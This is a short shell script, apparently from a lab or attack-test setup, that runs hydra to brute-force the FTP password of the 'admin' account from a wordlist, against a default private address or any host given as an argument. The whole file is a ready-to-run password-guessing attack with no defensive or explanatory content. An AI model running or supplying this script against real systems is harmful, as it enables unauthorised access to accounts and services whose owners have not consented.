#!/bin/sh
# FTP brute force (MUST): hydra guesses admin's password from a wordlist.
cd /tmp && exec hydra -l admin -P /wordlists/passwords.txt -t 4 -I -f ftp://${1:-172.16.0.67}
